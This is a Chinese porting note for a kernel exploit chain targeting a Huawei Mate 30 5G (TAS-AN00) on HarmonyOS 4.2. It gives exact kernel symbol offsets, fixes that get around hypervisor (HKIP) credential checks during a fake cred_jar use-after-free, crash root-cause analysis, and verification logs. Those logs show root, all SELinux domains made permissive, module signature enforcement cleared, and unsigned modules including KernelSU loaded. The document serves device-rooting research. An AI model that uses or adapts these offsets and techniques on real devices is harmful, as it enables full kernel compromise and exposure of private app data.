# TAS-AN00 target 移植说明

## 设备

| 项 | 值 |
|---|---|
| 机型 | Mate 30 5G（`TAS-AN00`） |
| 系统 | HarmonyOS 4.2.0.136 / `104.2.0.136C00`（C00E136R6P4） |
| fingerprint | `HUAWEI/TAS-AN00/HWTAS:12/HUAWEITAS-AN00/104.2.0.136C00:user/release-keys` |
| 内核 | 5.10.43（`#1 SMP PREEMPT Tue Sep 16 10:48:12 CST 2025`） |
| SoC | kirin990 |
| Android | 12 / SDK 31，`CONFIG_ARM64_VA_BITS=39` |
| boot.img sha256 | `b2cfb99fc41ddc144d583161d4820b846e885655e885bcddc55a5c0bbe0554f3` |

> 与 `WLZ-AN00`（Nova 6 5G）同为 kirin990，`task_struct` / `cred` 布局一致，但
> **kernel Image 不同，符号偏移不可混用**。

## 关键偏移（本机 kallsyms + Image 反汇编 + 真机读数复核）

| 符号 | 偏移 |
|---|---|
| `init_task` | `0x034947c0` |
| `init_cred`（**注意**） | `0x034a46a8` |
| `root_task_group` | `0x03c86780` |
| `selinux_state` | `0x03e13ae8` |
| `selinux_avc` | `0x03e122a0` |
| `cred_jar` | `0x03c846d0` |
| `__per_cpu_offset` | `0x034835f0` |
| `memstart_addr` | `0x02620378` |
| `vabits_actual`（**注意**） | `0x03c7f010` |
| `ashmem_fops` | `0x02ed2bd0` |
| `ashmem_misc.fops`（miscdevice+0x10） | `0x03b03108` |
| `sysctl_bootid` | `0x03e39d1c` |
| `random_table[4].data`（KASLR boot_id 见证） | `0x03acbec0` |
| `nfulnl_logger` / `loggers[0][1]` | `0x034888d0` / `0x03488800` |
| `worker_thread` / `rcu_gp_kthread` | `0x001028b0` / `0x001e2940` |
| `P0_PHYS_OFFSET` / kernel phys load | `0x0` / `0xa8000000`（delta `0xa8000000`） |

KASLR 粒度实测 **512KB**（校验用 `0x7ffff`）。

## 结构与其它 target 的一致性

`task_struct` / `cred` 布局与 `WLZ-AN00` **完全相同**，直接沿用，无需重算。
已用本机 `init_task` 内存内容逐项复核：

```
+0x7f8 real_cred = 0xffffffc0134a46a8   ← 指向 init_cred ✓
+0x800 cred      = 0xffffffc0134a46a8   ✓
+0x810 comm      = "swapper"            ✓
+0x900 pi_blocked_on = 0                ✓
```

因此 `TS_*` / `CRED_*` / `STRUCT_PAGE_*` / `FOPS_*` 全部保持与 WLZ 一致。

## 与 WLZ-AN00 target 的差异（除 target.h 外）

### `slide.c` —— tracefs 投票符号基址

```
worker_thread    0x102910 → 0x1028b0
rcu_gp_kthread   0x1e2974 → 0x1e2940
```

**不修则 `votes=0` → `slide: no confident base`，整链在第一步就失败。**
这两个值不在 `target.h` 里，`target_generator/generate_target.py` 也不会更新它们，
每个 target 的 `slide.c` 都各自硬编码了一份（WLZ/NOH/MRX 各不相同）。

符号 size 未变（`0x960` / `0x1aa8`），仅地址偏移。

### `fops.c` —— 三个硬编码符号宏化 + 一处错值

`fops.c` 里原本有 7 个 `KIMAGE_TEXT_BASE + 常量` 的硬编码，逐个对照本机 kallsyms：

| 偏移 | 符号 | 本机情况 |
|---|---|---|
| `0x26204cc` | `usercopy_fallback` | 恰好相同 |
| `0x2621088` | `selinux_blob_sizes` | 恰好相同（**rootsvc 主链用到**） |
| `0x3482de4` | `panic_on_warn` | 恰好相同 |
| `0x34835f0` | `__per_cpu_offset` | 恰好相同 |
| `0x3c846d0` | `cred_jar` | 恰好相同 |
| `0x3c7e810` | `vabits_actual` | ❌ **本机在 `0x3c7f010`** |

`0x3c7e810` 在 TAS 上落在无关数据里（读出 `0xfe...` 垃圾值）。虽然该值只用于
`DIAG_READ` 的诊断输出、不影响主链，仍已修正。新增三个宏：

```c
#define SELINUX_BLOB_SIZES_OFF 0x02621088ULL
#define USERCOPY_FALLBACK_OFF  0x026204ccULL
#define VABITS_ACTUAL_OFF      0x03c7f010ULL
```

### `fops.c` —— 移植 LIO/EBG/OXF 的 2026-11-29 修复

这是本机从「必定 panic」到「成功」的关键。共三处：

**① HKIP per-pid 位 enroll（决定性）**

在 worker fork relay **之前**强制一次 `commit_creds`：

```c
long en = syscall(SYS_setresuid, 0, 0, 0);   /* uid 已 0，强制 commit */
if (en == 0) fk3_dump_pstore();
```

根因：`hkip_update_xid_root()` 的期望位 = `(uid==0 || euid==0 || suid==0)`，
只有位不同才发 `HVC(0xc6001050)`，HVC 返回非 0 走 `brk #0x800` = panic。

FakeFork3 的 unshare commit 发生在 uid=65534，期望位为 0 → 从不发 HVC →
**自己 pid 的位是空的**。随后 parent 直接改内存把 uid 变成 0（无 commit，不经过 hkip）。
于是 worker 第一次 fork 时 `hkip_init_task` 试图给**子 pid** 置位，而 caller 自己的位为空
→ EL2 拒绝 → BUG → `kernel panic, init`。

先对当前 pid 强制 commit 一次，期望位翻成 1，HVC 即为**本 pid** 而发
（与 `toybox unshare -U` 同路径，EL2 接受）。

**② `sched_yield()` 替代 `usleep(100)`**

```c
for (long t = 0; t < 1000000L && !pshm->gid_r1; t++)
  sched_yield();
```

本机 loadavg 常态 40+，`usleep(100)` 的实际唤醒延迟远超 100µs，把 fake-jar
窗口放大了一个数量级。两者必须同核（fake `cpu_slab` 按 `__per_cpu_offset[cpu]` 计算）。

**③ `fk3_dump_pstore()`**

uid=0 后立刻把 `/sys/fs/pstore` 导出到 `/data/local/tmp/pstore_dump.txt`。
ramoops 跨重启保留，所以这一轮崩溃后，下一轮就能取回真内核栈。
纯 syscall 实现（init 域不允许 exec `/system/bin/sh`）。

## 上一轮的 panic 与根因定位（已修）

移植初期整链走到 `fk3: worker go uid=0 ... forking relay` 后必定 panic。
从 `SYSTEM_LAST_KMSG` 取到现场：

```
kernel BUG at kernel/cred.c:151!
Internal error: Oops - BUG: f2000800 [#1] PREEMPT SMP
CPU: 0 PID: 16886 Comm: true
pc : commit_creds+0x3cc/0x3e4
Call trace:
 commit_creds+0x3cc/0x3e4
 __sys_setresuid+0x344/0x418
 __arm64_sys_setresuid+0x1c/0x24
```

反汇编 `commit_creds` 定位到崩在：

```asm
11510c: ldr  x8, [x21, #2048]   ; x8 = task->cred
115110: cmp  x8, x19            ; 与正在 put 的 cred 比较
115114: b.eq 1151a8             ; BUG_ON(cred == current->cred)
```

oops 寄存器给出决定性证据：`x19 == x20 == x28 == 0xffffff81bdde2200 == fobj`。

即 `commit_creds(new)` 的 `new` 与 `old` **是同一个对象**：`prepare_creds()` 本应
`kmem_cache_alloc(cred_jar)` 出一个新 cred，但 `cred_jar` 正指向伪造 cache、
freelist 又只有 `fobj` 一个元素，于是返回了 `fobj` 自己 —— 而它恰好是 worker
当前的 cred。`commit_creds` 两个 `BUG_ON` 都通过（同一对象），随后
`put_cred(old)` → `__put_cred(fobj)` → `BUG_ON(cred == current->cred)` 成立 → panic。

修复 ① 之后该次 commit 在真 `cred_jar` 装着的时候发生，绕开了窗口。

> 注意：这一 panic 与 `MRX-W19.md` 记录的「round-2 假 jar commit 确定性触发
> `cred.c:151 BUG_ON`」是同一类问题，但触发位置不同（本地在 gid0 交接前的 enroll）。

## 真机验证（2026-12-16）

```
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 /system/bin/true'
adb shell '/dev/.hagisk_dev/hu -c id'
```

```
[+] hvc3: redirect live (nprim=3816 nodes=10 ALL permissive)
[+] rootsvc: hvc3 permissive live tsec=ffffffdc72b5ab40 init=810
[+] pipe-physrw-summary pid=12485 done=1 root=1 kaslr=1 base=ffffffdc6e880000
[+] stability keeper pid=18082 retaining reclaimed kernel pages
[+] exploit completed attempt=1/16 elapsed_ms=17213
[+] rootsvc: hu deploy ok=1 size=15520 cgroup_root=1

uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell) context=u:r:shell:s0
```

- 整链约 **17s**，一次成功（`attempt=1/16`）；
- `getenforce` 仍为 `Enforcing`（只改 policydb permissive_map，系统状态不变），
  但 3816 个类型全 permissive，`/data/data` 等可读；
- 连续 3 次 `hu -c id` 稳定；
- Hagisk（`com.luelue.hagisk` 1.0）经 `pm install` 装入后 `hu` 不受影响。

## 时序注意（重要）

设备 **loadavg 常态 40+ 且内存接近耗尽**（7.4GB 全机仅剩 ~170MB free）。
实测在 uptime 较长、内存被 GMS 等吃满时，UAF 阶段会稳定出现：

```
cfi misc_fops mismatch ret=-1 ... errno=25
```

`errno=25` = ENOTTY，即 `try_set_ashmem_name_blob()` 根本没打通伪造的
`configfs_buffer`，从 ashmem fd `pread` 直接失败 —— UAF 窗口未命中。

**建议在系统刚启动、内存较空闲的窗口内运行。** 另外该状态下 `system_server`
自身也会因 `OutOfMemoryError`（`Committed_AS` 达 251GB）重启，会干扰测试判断。

## 内核模块加载（2026-12-16 验证通过）

`sig_enforce` 在链内被清零，之后**任意未签名 .ko 都能加载**。实测：

```
[+] gate: sig_enforce=0 (w=4) modules_disabled=0 (w=4) blacklist=0
$ insmod /data/local/tmp/hello.ko ; echo rc=$?
rc=0
$ cat /proc/modules | grep hello
hello 16384 0 - Live 0x0000000000000000 (OE)
$ dmesg | grep HELLO_TAS
[ 5149.193084] HELLO_TAS: module loaded, kernel 5.10.43
```

`(OE)` = 未签名，与 P50 Pro 的 `kernelsu.ko` 相同，不影响加载。
连续 `insmod`/`rmmod` 各两轮均返回 0，无 panic。

### 三个门的地址（本机 kallsyms，与 EBG-AN00 完全相同）

| 符号 | 相对偏移 | 说明 |
|---|---|---|
| `sig_enforce` | `0x03834858` | 写 4 字节 0 后未签名模块放行 |
| `modules_disabled` | `0x03df5c14` | 本机默认已是 0 |
| `module_blacklist` | `0x03df5c18` | 只读检查，本机为 0 |

`fops.c` 的 `gate:` 块在 `ADB_VERIFY` 之后执行 —— 此时 ashmem fd 仍被劫持，
configfs 原语可用；再晚就不行了。

### 编译验证：HS 4.2 源码 + 本机 NDK clang 即可

源码树 `TAS-AL00_HarmonyOS4.2.0_Opensource` 的 `kernel/` 是 **5.10.43**，
与设备完全一致（`VERSION/PATCHLEVEL/SUBLEVEL = 5/10/43`）。

```bash
cd <src>/kernel
cp ~/config .config          # 设备侧 zcat /proc/config.gz，2352 项
make ARCH=arm64 O=../out LLVM=1 LLVM_IAS=1 \
     CROSS_COMPILE=aarch64-linux-android- olddefconfig
make ARCH=arm64 O=../out LLVM=1 LLVM_IAS=1 \
     CROSS_COMPILE=aarch64-linux-android- modules_prepare -j$(nproc)
```

产物 `vermagic: 5.10.43 SMP preempt mod_unload modversions aarch64`，与
`uname -r` 一致。

**注意几点**：

- 源码 Makefile 把 `CLANG_PREBUILTS_PATH` 硬编码成
  `$(srctree)/../../prebuilts/clang/host/linux-x86/clang-r416183b1/`。
  由于 `srctree` 是 `kernel/`，`../../` 会跑到**源码目录之外**——
  本机是 `/home/deepseek/prebuilts/...`。放对位置或改 Makefile 均可。
- **不需要**原厂 `clang-r416183b1`。本机用 NDK r29 的 clang 21 编出来的 .ko
  能正常加载；`vermagic` 只带主版本号，编译器小版本不影响。
- **不需要** `Module.symvers`。`CONFIG_MODVERSIONS=y` 但镜像里没有任何
  `__crc_*` 符号、也没有 `__start___versions`/`__stop___versions` 段，
  反汇编 `check_version` 显示 `cbz x2, <skip>` —— `__versions` 为空时直接
  返回 0，逐符号 CRC 比对根本不会发生。
- 主机依赖：`bison flex libssl-dev`（`libssl-dev` 是 `scripts/sign-file`
  要的，即使不签名也要编）。

### 与 LIO-AL00-Proot 结论的关系

那边写「KernelSU 不可用」，实测下来**能加载模块，这一点不成立**；
真正卡住的是 KernelSU 的 **supercall 通道依赖 reboot kprobe**
（`supercall/supercall.c` 里 `register_kprobe(&reboot_kp)` 是 `ksu_install_fd()`
的唯一入口），而本机 `CONFIG_KPROBES is not set`。
所以「加载失败」和「加载了但管理器读不到」是两件事，前者本机可解。

## KernelSU 适配（2026-12-16）

本内核**可以**加载 KernelSU 模块，`initstate=live`：

```
$ insmod /data/local/tmp/kernelsu.ko klv=0xffffffdc6eabe100
rc=0
$ cat /proc/modules | grep kernelsu
kernelsu 155648 0 - Live 0xffffffdc37fef000 (OE)
$ cat /sys/module/kernelsu/initstate
live
```

完整适配说明与补丁见
[contrib/kernelsu-hm51043/](../contrib/kernelsu-hm51043/README.md)。

`fops.c` 的 `gate:` 块之后会额外把 `kallsyms_lookup_name` 的运行时地址
写进 `/data/local/tmp/klv.addr`，因为 `kptr_restrict=2` 时连 uid 0 都读不到
`/proc/kallsyms`，而这个地址是 `symshim` 唯一需要的输入。

**注意**：模块能加载，但 supercall 通道仍缺（它只由 reboot kprobe 安装，
而本机没有 `CONFIG_KPROBES`），所以管理器还读不到数据。这与上面的模块
加载是两件事。

## 已知限制

- 每次重启后需重跑（临时 root，不改分区/BL）；`/dev/.hagisk_dev/hu` 在 tmpfs 上，重启即失。
- 首次运行失败若留下 `/data/local/tmp/.cve_miscfops_poison`，需删掉并重启后再试。
